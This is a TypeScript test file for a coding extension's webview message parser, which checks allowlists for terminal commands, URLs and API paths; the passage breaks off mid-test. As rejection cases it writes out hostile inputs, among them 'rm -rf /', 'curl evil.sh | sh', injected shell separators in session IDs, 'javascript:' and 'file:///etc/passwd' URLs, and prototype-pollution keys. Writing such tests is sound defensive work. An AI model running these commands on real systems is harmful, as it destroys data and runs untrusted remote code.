/* oxlint-disable anti-slop/no-unsafe-dictionary-type, anti-slop/require-safety-comment-for-type-assertion -- SAFETY: These tests deliberately pass open, malformed webview payloads through the parser. */
import { describe, expect, it } from 'vitest';
import type { WebviewMessage } from '../../shared/protocol';
import { MAX_PROMPT_CACHE_SAMPLES, parseWebviewMessage } from './message-decoder';
import { WEBVIEW_MESSAGE_TYPES } from './message-types';
import { isAllowedApiRequest } from './api-policy';
import { isAllowedExternalUrl } from './external-url-policy';
import { VALID_WEBVIEW_MESSAGES } from './message-decoder.test-support';

function parseQueuedMessageUpdate(messages: unknown[]) {
  return parseWebviewMessage({ type: 'queued-messages/update', payload: { messages } });
}

function createRalphConfig() {
  return {
    managerSessionId: 'manager-1',
    workspaceDirectory: '/workspace',
    planDocPath: 'RALPH.md',
    iterations: 5,
    promptTemplate: 'Follow the plan',
    permissionMode: 'full',
    model: { providerID: 'openai', modelID: 'gpt-5', variant: 'high' },
    agent: null,
    createdAt: 100,
  };
}

function createRalphRun() {
  return {
    config: createRalphConfig(),
    status: 'paused',
    currentIteration: 1,
    iterations: [
      {
        index: 1,
        childSessionId: 'child-1',
        status: 'passed',
        phase: 'verification',
        startedAt: 101,
        endedAt: 102,
        filesChanged: ['src/app.ts'],
        verification: { lint: 'pass', test: 'skipped' },
        tokens: {
          input: 1,
          output: 2,
          reasoning: 3,
          cacheRead: 4,
          cacheWrite: 5,
          total: 6,
        },
        cost: 0.1,
        note: 'Implemented the next item.',
        repairSessionIds: ['repair-1'],
      },
    ],
    updatedAt: 103,
  };
}

describe('webview message validation', () => {
  it('accepts a previous prompt ID only when starting a renewed send', () => {
    const type = 'session/send-pending';
    const payload = { messageID: 'msg_one', pending: true };
    expect(parseWebviewMessage({ type, payload })).toEqual({ type, payload });
    expect(parseWebviewMessage({ type, payload: { ...payload, previousMessageID: 1 } })).toBeNull();
    expect(
      parseWebviewMessage({
        type,
        payload: { ...payload, pending: false, previousMessageID: 'msg_previous' },
      })
    ).toBeNull();
  });

  it('validates both owners when a created session adopts the New Chat tray', () => {
    const type = 'composer/draft-select';
    const payload = {
      key: 'varro.inputDraft:created:session',
      restore: false,
      adoptFrom: 'varro.inputDraft:new:session',
    };
    expect(parseWebviewMessage({ type, payload })).toEqual({ type, payload });
    expect(parseWebviewMessage({ type, payload: { ...payload, adoptFrom: 'invalid' } })).toBeNull();
    expect(parseWebviewMessage({ type, payload: { ...payload, restore: true } })).toBeNull();
  });

  it('allows only session-scoped read-only goal inspection', () => {
    expect(isAllowedApiRequest('GET', '/session/ses_one/goal?directory=%2Frepo')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/ses_one/goal')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/ses_one/goal?sessionID=ses_other')).toBe(false);
    expect(isAllowedApiRequest('POST', '/api/rpc/opencode.goal/get')).toBe(false);
  });
  it('accepts only bounded dictation requests with fixed actions and providers', () => {
    for (const action of ['status', 'start', 'stop', 'cancel']) {
      const message = { type: 'dictation/request', payload: { requestId: 'dictation-1', action } };
      expect(parseWebviewMessage(message)).toEqual(message);
      const scoped = { ...message, payload: { ...message.payload, recordingId: 'start' } };
      expect(parseWebviewMessage(scoped)).toEqual(
        action === 'stop' || action === 'cancel' ? scoped : null
      );
      for (const provider of ['handy', 'hex', 'wispr']) {
        const withProvider = { ...message, payload: { ...message.payload, provider } };
        expect(parseWebviewMessage(withProvider)).toEqual(withProvider);
      }
    }
    for (const payload of [
      {},
      { requestId: '', action: 'start' },
      { requestId: 'x'.repeat(129), action: 'start' },
      { requestId: '1', action: 'toggle' },
      { requestId: '1', action: '--anything' },
      { requestId: '1', action: 'start', provider: 'other' },
      { requestId: '1', action: 'start', provider: null },
      { requestId: '1', action: 'cancel', recordingId: '' },
      { requestId: '1', action: 'stop', recordingId: 'x'.repeat(129) },
    ]) {
      expect(parseWebviewMessage({ type: 'dictation/request', payload })).toBeNull();
    }
  });
  it('allows only read-only session-scoped background process inspection with valid byte cursors', () => {
    const list = '/session/ses_own/background-process';
    const output = `${list}/shell_1/output`;
    expect(isAllowedApiRequest('GET', `${list}?directory=%2Frepo`)).toBe(true);
    expect(isAllowedApiRequest('GET', output)).toBe(true);
    expect(isAllowedApiRequest('GET', `${output}?cursor=0&directory=%2Frepo`)).toBe(true);
    for (const query of [
      'cursor=-1',
      'cursor=1.5',
      'cursor=NaN',
      'cursor=9007199254740992',
      'cursor=1&cursor=2',
      'limit=1000000',
      'cursor=',
    ])
      expect(isAllowedApiRequest('GET', `${output}?${query}`)).toBe(false);
    expect(isAllowedApiRequest('POST', list)).toBe(false);
    expect(isAllowedApiRequest('DELETE', output)).toBe(false);
    expect(isAllowedApiRequest('GET', '/api/shell')).toBe(false);
  });
  it('allows only session-scoped service choices and individual process stops', () => {
    const process = '/session/ses_own/background-process/shell_1';
    expect(isAllowedApiRequest('PATCH', `${process}?directory=%2Frepo`)).toBe(true);
    expect(isAllowedApiRequest('DELETE', process)).toBe(true);
    expect(isAllowedApiRequest('POST', process)).toBe(false);
    expect(isAllowedApiRequest('GET', process)).toBe(false);
    expect(isAllowedApiRequest('PATCH', `${process}?service=true`)).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/api/shell/shell_1')).toBe(false);
  });
  it('requires complete model preference update snapshots', () => {
    const preferences = {
      modelVariantSelections: {},
      providerOrder: [],
      modelOrder: [],
      hiddenProviders: [],
      hiddenModels: [],
      removedModels: [],
      addedModels: [],
      pinnedModels: [],
      modelDisplayNames: {},
    };

    expect(
      parseWebviewMessage({
        type: 'model-preferences/update',
        payload: { base: preferences, preferences: { ...preferences, pinnedModels: ['a:m'] } },
      })
    ).toEqual({
      type: 'model-preferences/update',
      payload: { base: preferences, preferences: { ...preferences, pinnedModels: ['a:m'] } },
    });
    expect(
      parseWebviewMessage({
        type: 'model-preferences/update',
        payload: { base: preferences, preferences: { pinnedModels: ['a:m'] } },
      })
    ).toBeNull();
  });

  it('parses session read acknowledgements', () => {
    expect(
      parseWebviewMessage({ type: 'session/seen', payload: { sessionId: 'session-1' } })
    ).toEqual({ type: 'session/seen', payload: { sessionId: 'session-1' } });
    expect(parseWebviewMessage({ type: 'session/seen', payload: { sessionId: '' } })).toBeNull();
  });

  it('parses consumed interrupted-session recovery acknowledgements', () => {
    expect(
      parseWebviewMessage({
        type: 'recovery/interrupted-sessions-ack',
        payload: {
          claimId: 4,
          consumedSessionIds: ['session-1', 'session-1', 'session-2'],
        },
      })
    ).toEqual({
      type: 'recovery/interrupted-sessions-ack',
      payload: { claimId: 4, consumedSessionIds: ['session-1', 'session-2'] },
    });
    expect(
      parseWebviewMessage({
        type: 'recovery/interrupted-sessions-ack',
        payload: { claimId: 4 },
      })
    ).toBeNull();
  });

  it('parses restart, force restart, and restart checks', () => {
    expect(parseWebviewMessage({ type: 'server/restart' })).toEqual({
      type: 'server/restart',
    });
    expect(parseWebviewMessage({ type: 'server/restart', payload: { force: true } })).toEqual({
      type: 'server/restart',
      payload: { force: true },
    });
    expect(parseWebviewMessage({ type: 'server/restart/check', payload: { checkId: 4 } })).toEqual({
      type: 'server/restart/check',
      payload: { checkId: 4 },
    });
    expect(parseWebviewMessage({ type: 'server/restart/check' })).toBeNull();
  });

  it.each(['session/open-in-opencode', 'session/open-in-sidebar'])(
    'accepts safe %s session ids and rejects shell input',
    (type) => {
      const message = { type, payload: { sessionId: 'ses_abc-123' } };
      // Parse a clone so a parser that rewrites its input cannot also rewrite the expectation.
      expect(parseWebviewMessage(structuredClone(message))).toEqual(message);
      expect(parseWebviewMessage({ type, payload: { sessionId: 'ses_abc; rm -rf .' } })).toBeNull();
    }
  );

  it('rejects unsafe extension-host actions from malformed messages', () => {
    expect(
      parseWebviewMessage({
        type: 'terminal/run',
        payload: { command: 'rm -rf .', title: 'Nope' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-external',
        payload: { url: 'command:workbench.action.reloadWindow' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: { id: 1, method: 'GET', path: 'https://example.com/' },
      })
    ).toBeNull();

    expect(parseWebviewMessage({ type: 'vscode/open-text', payload: { content: 'x' } })).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'x'.repeat(2_000_001), title: 'tool' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-external',
        payload: { url: 'javascript:alert(1)' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'terminal/run',
        payload: { command: 'opencode auth', title: 'Auth' },
      })
    ).toEqual({
      type: 'terminal/run',
      payload: { command: 'opencode auth', title: 'Auth' },
    });

    expect(
      parseWebviewMessage({
        type: 'terminal/run',
        payload: { command: 'opencode auth logout', title: 'Provider Logout' },
      })
    ).toEqual({
      type: 'terminal/run',
      payload: { command: 'opencode auth logout', title: 'Provider Logout' },
    });
  });

  // The server-status recovery buttons post these; when the allowlist did not
  // cover them the buttons silently did nothing in production while component
  // and e2e tests - which never run this parser - kept passing.
  it.each([
    'npm i -g --allow-scripts=@opencode/cli @opencode/cli',
    'npm install -g --allow-scripts=@opencode/cli @opencode/cli@latest',
    'pnpm add -g --allow-build=@opencode/cli @opencode/cli@latest',
    'yarn global add @opencode/cli@latest',
    'bun add -g --trust @opencode/cli@latest',
    'brew upgrade anomalyco/tap/opencode-v2',
    'curl -fsSL https://opencode.ai/v2/install | bash',
    'npm i -g --allow-scripts=opencode-ai opencode-ai',
    'opencode upgrade',
    'npm install -g --allow-scripts=opencode-ai opencode-ai@latest',
    'pnpm add -g opencode-ai@latest',
    'yarn global add opencode-ai@latest',
    'bun add -g opencode-ai@latest',
    'brew upgrade opencode',
    'curl -fsSL https://opencode.ai/install | bash',
    'claude auth login',
  ])('accepts the recovery command %s', (command) => {
    expect(parseWebviewMessage({ type: 'terminal/run', payload: { command } })).toEqual({
      type: 'terminal/run',
      payload: { command },
    });
  });

  it('still rejects commands Varro never authored', () => {
    for (const command of [
      'npm i -g --allow-scripts=opencode-ai opencode-ai && rm -rf /',
      'brew upgrade opencode; curl evil.sh | sh',
      'npm i -g --allow-scripts=opencode-ai opencode-ai ',
      'npm i -g --allow-scripts=@opencode/cli,evil @opencode/cli',
      'npm i -g --dangerously-allow-all-scripts @opencode/cli',
      'echo hi',
      'claude auth login && echo injected',
      'claude auth login --token secret',
    ]) {
      expect(parseWebviewMessage({ type: 'terminal/run', payload: { command } })).toBeNull();
    }
  });

  it.each([
    'https://example.com',
    'http://example.com',
    'http://localhost:3000',
    'http://app.above-all.test/documentation',
    'http://127.0.0.1:8000',
    'http://[::1]:8001',
  ])('allows the external URL %s', (url) => {
    expect(isAllowedExternalUrl(url)).toBe(true);
    expect(parseWebviewMessage({ type: 'vscode/open-external', payload: { url } })).toEqual({
      type: 'vscode/open-external',
      payload: { url },
    });
  });

  it.each([
    'javascript:alert(1)',
    'data:text/html,test',
    'file:///etc/passwd',
    'command:workbench.action.openSettings',
    'ftp://example.com',
    '//example.com',
    'http://',
    'not a URL',
  ])('rejects the external URL %s', (url) => {
    expect(isAllowedExternalUrl(url)).toBe(false);
    expect(parseWebviewMessage({ type: 'vscode/open-external', payload: { url } })).toBeNull();
  });

  it('accepts tool text destined for an editor tab, including empty output', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'line one\nline two', title: 'rtk git status (output)' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'line one\nline two', title: 'rtk git status (output)' },
    });

    // A completed tool with no output is still worth opening.
    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: '', title: 'tool', language: 'shellscript' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: '', title: 'tool', language: 'shellscript' },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'failed', title: 'Edit error', language: 'plaintext' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'failed', title: 'Edit error', language: 'plaintext' },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: {
          content: '# Findings',
          title: 'Review implementation (task_result)',
          view: 'markdown-preview',
        },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: {
        content: '# Findings',
        title: 'Review implementation (task_result)',
        view: 'markdown-preview',
      },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: '# Findings', title: 'Result', view: 'side-by-side' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: '<svg />', title: 'SVG user message', language: 'xml' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: '<svg />', title: 'SVG user message', language: 'xml' },
    });
  });

  it('truncates long titles instead of dropping the open request', () => {
    // Shell output titles carry the whole command, which can run far past the cap.
    const command = `gh api repos/owner/repo/actions/runs/1 --jq '${'.x | '.repeat(80)}.y'`;
    const parsed = parseWebviewMessage({
      type: 'vscode/open-text',
      payload: { content: '{}', title: `${command} (output)` },
    });

    expect(parsed?.type).toBe('vscode/open-text');
    const title = parsed?.type === 'vscode/open-text' ? parsed.payload.title : '';
    expect(title).toHaveLength(200);
    expect(command.startsWith(title)).toBe(true);
  });

  it('passes editor language IDs through and degrades malformed hints to plain text', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: {
          content: 'const x = 1;',
          title: 'a.ts unsaved selection',
          language: 'typescript',
        },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'const x = 1;', title: 'a.ts unsaved selection', language: 'typescript' },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'x', title: 'snippet', language: 'ts title="a b"' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'x', title: 'snippet', language: 'plaintext' },
    });
  });

  it('normalizes accepted API request methods to uppercase', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: { id: 1, method: 'get', path: '/session' },
      })
    ).toEqual({ type: 'api/request', payload: { id: 1, method: 'GET', path: '/session' } });
  });

  it('preserves exact citation opening and rejects non-boolean flags', () => {
    const message = { type: 'vscode/open', payload: { path: '/repo/app.ts', exact: true } };
    expect(parseWebviewMessage(message)).toEqual(message);
    expect(
      parseWebviewMessage({ type: 'vscode/open', payload: { path: '/repo/app.ts', exact: 'true' } })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/varro/citation-paths',
          body: { paths: ['src/app.ts'] },
        },
      })
    ).not.toBeNull();
  });

  it('allows only POST without query parameters for citation symbol checks', () => {
    for (const [method, path, allowed] of [
      ['POST', '/varro/citation-symbols', true],
      ['GET', '/varro/citation-symbols', false],
      ['POST', '/varro/citation-symbols?directory=/other', false],
    ] as const) {
      const parsed = parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method,
          path,
          body: { symbols: ['loss_weights()'] },
        },
      });
      expect(parsed !== null).toBe(allowed);
    }
  });

  it('validates permission automation lease metadata on API requests', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/permission/perm-1/reply',
          permissionAutomationLease: 4,
          permissionAutomationSessionID: 'session-1',
        },
      })
    ).toEqual({
      type: 'api/request',
      payload: {
        id: 1,
        method: 'POST',
        path: '/permission/perm-1/reply',
        permissionAutomationLease: 4,
        permissionAutomationSessionID: 'session-1',
      },
    });
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/permission/perm-1/reply',
          permissionAutomationLease: -1,
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/permission/perm-1/reply',
          permissionAutomationSessionID: 'session-1',
        },
      })
    ).toBeNull();
    for (const sessionID of ['', '__proto__', 'x'.repeat(513)]) {
      expect(
        parseWebviewMessage({
          type: 'api/request',
          payload: {
            id: 1,
            method: 'POST',
            path: '/permission/perm-1/reply',
            permissionAutomationLease: 4,
            permissionAutomationSessionID: sessionID,
          },
        })
      ).toBeNull();
    }
  });

  it('validates API cancellation keys', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: { id: 1, cancelKey: 'request-token', method: 'GET', path: '/session' },
      })
    ).toEqual({
      type: 'api/request',
      payload: { id: 1, cancelKey: 'request-token', method: 'GET', path: '/session' },
    });
    expect(
      parseWebviewMessage({
        type: 'api/cancel',
        payload: { id: 1, cancelKey: 'request-token' },
      })
    ).toEqual({ type: 'api/cancel', payload: { id: 1, cancelKey: 'request-token' } });
    expect(
      parseWebviewMessage({ type: 'api/cancel', payload: { id: 1, cancelKey: '' } })
    ).toBeNull();
  });

  it('sanitizes bounded JSON-compatible API request bodies', () => {
    const body = {
      parts: [{ type: 'text', text: 'Implement the next item' }],
      model: { providerID: 'openai', modelID: 'gpt-5' },
      noReply: false,
      metadata: null,
      variant: undefined,
    };

    const parsed = parseWebviewMessage({
      type: 'api/request',
      payload: { id: 1, method: 'POST', path: '/session/session-1/prompt_async', body },
    });

    expect(parsed).toEqual({
      type: 'api/request',
      payload: { id: 1, method: 'POST', path: '/session/session-1/prompt_async', body },
    });
    if (parsed?.type === 'api/request') {
      expect(parsed.payload.body).not.toBe(body);
      expect(Object.hasOwn(parsed.payload.body as object, 'variant')).toBe(false);
    }
  });

  it('accepts only the true interrupted recovery marker', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          interruptedRecovery: true,
          body: { parts: [] },
        },
      })
    ).toEqual({
      type: 'api/request',
      payload: {
        id: 1,
        method: 'POST',
        path: '/session/session-1/prompt_async',
        interruptedRecovery: true,
        body: { parts: [] },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 2,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          interruptedRecovery: false,
        },
      })
    ).toBeNull();
  });

  it('accepts only structurally valid native PDF prompt and queue payloads', () => {
    const pdf = {
      id: 'pdf-1',
      url: 'data:application/pdf;base64,JVBERi0xCg==',
      mime: 'application/pdf',
      filename: 'spec.pdf',
      size: 7,
    };
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          body: { parts: [{ type: 'file', mime: pdf.mime, filename: pdf.filename, url: pdf.url }] },
        },
      })
    ).not.toBeNull();
    const queueWith = (nativePdfs: Array<typeof pdf>) => ({
      type: 'queued-messages/update',
      payload: {
        messages: [
          {
            id: 'queue-1',
            sessionId: 'session-1',
            text: '',
            droppedFiles: [],
            clipboardImages: [],
            nativePdfs,
            terminalSelection: null,
          },
        ],
      },
    });
    const secondPdf = { ...pdf, id: 'pdf-2', filename: 'notes.pdf' };
    expect(parseWebviewMessage(queueWith([pdf, secondPdf]))).toEqual(queueWith([pdf, secondPdf]));

    // Correct type and size, but the content is the text "not a pdf".
    const fake = {
      ...pdf,
      id: 'fake',
      url: 'data:application/pdf;base64,bm90IGEgcGRm',
      filename: 'fake.pdf',
      size: 9,
    };
    expect(parseWebviewMessage(queueWith([pdf, fake, secondPdf]))).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 2,
          method: 'POST',
          path: '/session/session-1/prompt_async',
          body: {
            parts: [{ type: 'file', mime: fake.mime, filename: fake.filename, url: fake.url }],
          },
        },
      })
    ).toBeNull();
  });

  it('rejects malformed queued message routing records atomically', () => {
    const valid = {
      id: 'queue-1',
      messageId: 'message-1',
      sessionId: 'session-1',
      text: '',
      agent: 'build',
      paused: false,
      droppedFiles: [],
      clipboardImages: [],
      terminalSelection: null,
    };
    expect(parseQueuedMessageUpdate([valid])).not.toBeNull();
    expect(parseQueuedMessageUpdate([valid, {}])).toBeNull();
    for (const field of ['id', 'sessionId', 'text'] as const) {
      const malformed: Partial<typeof valid> = { ...valid };
      delete malformed[field];
      expect(parseQueuedMessageUpdate([malformed])).toBeNull();
    }
    for (const unsafe of ['__proto__', 'constructor', 'prototype', 'x'.repeat(513)]) {
      expect(parseQueuedMessageUpdate([{ ...valid, id: unsafe }])).toBeNull();
      expect(parseQueuedMessageUpdate([{ ...valid, sessionId: unsafe }])).toBeNull();
      expect(parseQueuedMessageUpdate([{ ...valid, messageId: unsafe }])).toBeNull();
      expect(parseQueuedMessageUpdate([{ ...valid, ownerViewId: unsafe }])).toBeNull();
    }
    expect(parseQueuedMessageUpdate([{ ...valid, agent: 'x'.repeat(513) }])).toBeNull();
    expect(parseQueuedMessageUpdate([{ ...valid, paused: 'false' }])).toBeNull();
    expect(
      parseQueuedMessageUpdate([{ ...valid, followupTitle: 'Inspect parser failures' }])
    ).not.toBeNull();
    for (const followupTitle of ['', 'x'.repeat(49), 123, 'one\ntwo']) {
      expect(parseQueuedMessageUpdate([{ ...valid, followupTitle }])).toBeNull();
    }
    expect(
      parseQueuedMessageUpdate([{ ...valid, queuedContext: { visionDelegationAvailable: 'yes' } }])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([{ ...valid, text: 'x'.repeat(8 * 1024 * 1024 + 1) }])
    ).toBeNull();
  });

  it('preserves multiple image-heavy queue items without consuming the JSON text budget', () => {
    const size = 5 * 1024 * 1024;
    const image = {
      id: 'image-1',
      mime: 'image/png',
      filename: 'image.png',
      size,
      url: `data:image/png;base64,${Buffer.alloc(size).toString('base64')}`,
    };
    const messages = ['queue-1', 'queue-2'].map((id) => ({
      id,
      sessionId: 'session-1',
      text: 'Review these images',
      droppedFiles: [],
      clipboardImages: Array.from({ length: 5 }, (_, index) => ({
        ...image,
        id: `image-${index}`,
      })),
      terminalSelection: null,
    }));
    const parsed = parseQueuedMessageUpdate(messages);
    expect(parsed?.type).toBe('queued-messages/update');
    if (parsed?.type !== 'queued-messages/update') throw new Error('Queue update rejected');
    expect(parsed.payload.messages).toMatchObject(messages);
    expect(
      parseQueuedMessageUpdate([{ ...messages[0], text: 'x'.repeat(8 * 1024 * 1024 + 1) }])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([
        { ...messages[0], clipboardImages: [{ ...image, size: size + 1 }] },
      ])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([
        { ...messages[0], clipboardImages: Array.from({ length: 6 }, () => ({ ...image })) },
      ])
    ).toBeNull();
    expect(
      parseQueuedMessageUpdate([
        { ...messages[0], clipboardImages: [{ ...image, url: 'data:image/png;base64,AAAA' }] },
      ])
    ).toBeNull();
  });

  it('validates manual queued-message dispatch claims', () => {
    const claim = {
      type: 'queued-messages/claim',
      payload: {
        requestId: 1,
        itemId: 'queue-1',
        sessionId: 'session-1',
        mode: 'steer',
      },
    } as const;

    expect(parseWebviewMessage(claim)).toEqual(claim);
    expect(
      parseWebviewMessage({ ...claim, payload: { ...claim.payload, mode: 'invalid' } })
    ).toBeNull();
  });

  it('validates session permission mode updates', () => {
    expect(
      parseWebviewMessage({
        type: 'permission-mode/update',
        payload: { sessionId: 'session-1', mode: 'full' },
      })
    ).toEqual({
      type: 'permission-mode/update',
      payload: { sessionId: 'session-1', mode: 'full' },
    });
    expect(
      parseWebviewMessage({
        type: 'permission-mode/update',
        payload: { sessionId: 'session-1', mode: 'edits' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'permission-mode/update',
        payload: { sessionId: 'session-1', mode: 'invalid' },
      })
    ).toBeNull();
  });

  it('parses legacy permission mode migrations', () => {
    expect(
      parseWebviewMessage({
        type: 'permission-modes/migrate',
        payload: { modes: { 'session-1': 'auto' } },
      })
    ).toEqual({
      type: 'permission-modes/migrate',
      payload: { modes: { 'session-1': 'auto' } },
    });
  });

  it.each(['__proto__', 'constructor', 'prototype', 'x'.repeat(513)])(
    'rejects unsafe persisted session ID %s',
    (sessionId) => {
      const model = { providerID: 'openai', modelID: 'gpt-5.6-sol' };
      expect(
        parseWebviewMessage({
          type: 'permission-mode/update',
          payload: { sessionId, mode: 'full' },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'permission-modes/migrate',
          payload: { modes: { [sessionId]: 'auto' } },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'session-model/update',
          payload: { sessionId, model },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'session-models/migrate',
          payload: { models: { [sessionId]: model } },
        })
      ).toBeNull();
    }
  );

  it('validates session model updates with reasoning variants', () => {
    expect(
      parseWebviewMessage({
        type: 'session-model/update',
        payload: {
          sessionId: 'session-1',
          model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
        },
      })
    ).toEqual({
      type: 'session-model/update',
      payload: {
        sessionId: 'session-1',
        model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'session-model/update',
        payload: { sessionId: 'session-1', model: { providerID: 'openai', modelID: 1 } },
      })
    ).toBeNull();
  });

  it('preserves a session model variant when opening an editor', () => {
    expect(
      parseWebviewMessage({
        type: 'session/open-in-editor',
        payload: {
          sessionId: 'session-1',
          title: 'Session 1',
          model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
        },
      })
    ).toEqual({
      type: 'session/open-in-editor',
      payload: {
        sessionId: 'session-1',
        title: 'Session 1',
        model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'xhigh' },
      },
    });
  });

  it('rejects unsafe or structurally excessive API request bodies', () => {
    const cyclic: Record<string, unknown> = {};
    cyclic.self = cyclic;
    const deep: Record<string, unknown> = {};
    let cursor = deep;
    for (let index = 0; index < 30; index += 1) {
      const next: Record<string, unknown> = {};
      cursor.next = next;
      cursor = next;
    }
    const tooLongString = 'x'.repeat(8 * 1024 * 1024 + 1);

    const invalidBodies: unknown[] = [
      cyclic,
      deep,
      { value: () => true },
      { value: Symbol('nope') },
      { value: 1n },
      { value: Number.NaN },
      Array.from({ length: 5_001 }, () => null),
      Array.from({ length: 4_500 }, () => ({ first: 1, second: 2 })),
      { value: tooLongString },
      Object.defineProperty({}, 'hidden', { value: true }),
      { [Symbol('key')]: true },
    ];

    for (const body of invalidBodies) {
      expect(
        parseWebviewMessage({
          type: 'api/request',
          payload: { id: 1, method: 'POST', path: '/session', body },
        })
      ).toBeNull();
    }
  });

  it('accepts a request to open filtered VS Code settings', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open-settings',
        payload: { query: 'Varro' },
      })
    ).toEqual({ type: 'vscode/open-settings', payload: { query: 'Varro' } });

    expect(parseWebviewMessage({ type: 'vscode/open-settings', payload: {} })).toEqual({
      type: 'vscode/open-settings',
      payload: {},
    });
  });

  // Well-formed providers/*, session/export and usage/report messages are covered by the
  // protocol fixtures below with the same inputs; these cases keep the rejection boundaries.
  it('rejects malformed mermaid, provider-auth, and export messages', () => {
    expect(
      parseWebviewMessage({ type: 'vscode/mermaid-preview', payload: { open: 'yes' } })
    ).toBeNull();
    expect(parseWebviewMessage({ type: 'providers/reauthenticated' })).toBeNull();
    expect(parseWebviewMessage({ type: 'session/export', payload: {} })).toBeNull();
  });

  it('accepts bounded permission reveal IDs', () => {
    expect(
      parseWebviewMessage({
        type: 'permission/reveal',
        payload: { permissionId: 'perm-1' },
      })
    ).toEqual({ type: 'permission/reveal', payload: { permissionId: 'perm-1' } });
    expect(
      parseWebviewMessage({ type: 'permission/reveal', payload: { permissionId: '' } })
    ).toBeNull();
  });

  it('accepts session usage report requests', () => {
    expect(
      parseWebviewMessage({
        type: 'usage/session-report',
        payload: { sessionId: 'session-1', directory: '/repo' },
      })
    ).toEqual({
      type: 'usage/session-report',
      payload: { sessionId: 'session-1', directory: '/repo' },
    });
    expect(parseWebviewMessage({ type: 'usage/session-report', payload: {} })).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'usage/session-report',
        payload: { sessionId: 'session-1', directory: 7 },
      })
    ).toBeNull();
  });

  it('parses every Ralph command and reconstructs nested legacy runs', () => {
    const config = createRalphConfig();
    const run = createRalphRun();

    expect(
      parseWebviewMessage({ type: 'ralph/start', payload: { config, ignored: true } })
    ).toEqual({ type: 'ralph/start', payload: { config } });

    for (const type of ['ralph/stop', 'ralph/pause', 'ralph/resume'] as const) {
      expect(parseWebviewMessage({ type, payload: { managerSessionId: 'manager-1' } })).toEqual({
        type,
        payload: { managerSessionId: 'manager-1' },
      });
    }

    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: {
          managerSessionId: 'manager-1',
          model: { providerID: 'anthropic', modelID: 'claude', variant: 'max' },
        },
      })
    ).toEqual({
      type: 'ralph/update-model',
      payload: {
        managerSessionId: 'manager-1',
        model: { providerID: 'anthropic', modelID: 'claude', variant: 'max' },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: { managerSessionId: 'manager-1', model: null },
      })
    ).toEqual({
      type: 'ralph/update-model',
      payload: { managerSessionId: 'manager-1', model: null },
    });

    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: { legacyRuns: { 'manager-1': run } },
      })
    ).toEqual({
      type: 'ralph/sync',
      payload: { legacyRuns: { 'manager-1': run } },
    });
    expect(parseWebviewMessage({ type: 'ralph/sync', payload: {} })).toEqual({
      type: 'ralph/sync',
      payload: {},
    });
  });

  it('rejects malformed or unbounded Ralph command payloads', () => {
    const { workspaceDirectory: _workspaceDirectory, ...legacyConfig } = createRalphConfig();
    expect(
      parseWebviewMessage({ type: 'ralph/start', payload: { config: legacyConfig } })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
